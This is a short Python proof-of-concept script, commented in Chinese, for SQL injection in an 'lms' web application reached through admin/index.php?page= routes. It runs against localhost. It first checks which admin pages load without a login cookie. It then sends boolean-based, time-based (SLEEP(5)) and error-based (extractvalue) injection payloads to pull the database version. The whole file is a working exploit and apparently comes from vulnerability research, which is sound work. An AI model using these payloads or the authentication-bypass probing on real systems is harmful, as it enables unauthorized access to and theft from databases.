# -*- coding: utf-8 -*-
"""lms (17268) SQLi PoC v2：经 admin/index.php?page= 路由（无 Cookie）。仅 127.0.0.1。"""
import re
import sys
import time
import urllib.parse
import urllib.request

sys.stdout.reconfigure(encoding="utf-8", errors="replace")
BASE = "http://127.0.0.1:8167/admin/index.php"
SAFE = "?=&,/"


def get(qs, timeout=30):
    u = BASE + urllib.parse.quote("?" + qs, safe=SAFE)
    t0 = time.time()
    try:
        r = urllib.request.urlopen(u, timeout=timeout)
        return r.read().decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace"), round(time.time() - t0, 2)


print("== 路由可达性（无 Cookie）==")
for pg in ["user/manage_user", "item/manage_item", "item/view_item", "damage/view_damage"]:
    b, dt = get(f"page={pg}&id=1")
    print(f"{pg:26} len={len(b)} 无登录跳转={'login' not in b[:300].lower()}")

print("\n== manage_user 注入（字符串闭合）==")
a, _ = get("page=user/manage_user&id=1' AND '1'='1")
b, _ = get("page=user/manage_user&id=1' AND '1'='2")
print("TRUE:", len(a), "FALSE:", len(b), "差异:", len(a) != len(b))
c, dt = get("page=user/manage_user&id=1' AND SLEEP(5)-- -", timeout=30)
print("SLEEP(5):", dt, "s")
d, _ = get("page=user/manage_user&id=1' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))-- -")
m = re.search(r"~([^~]{2,40})~", d)
print("extractvalue:", m.group(1) if m else f"len={len(d)}")
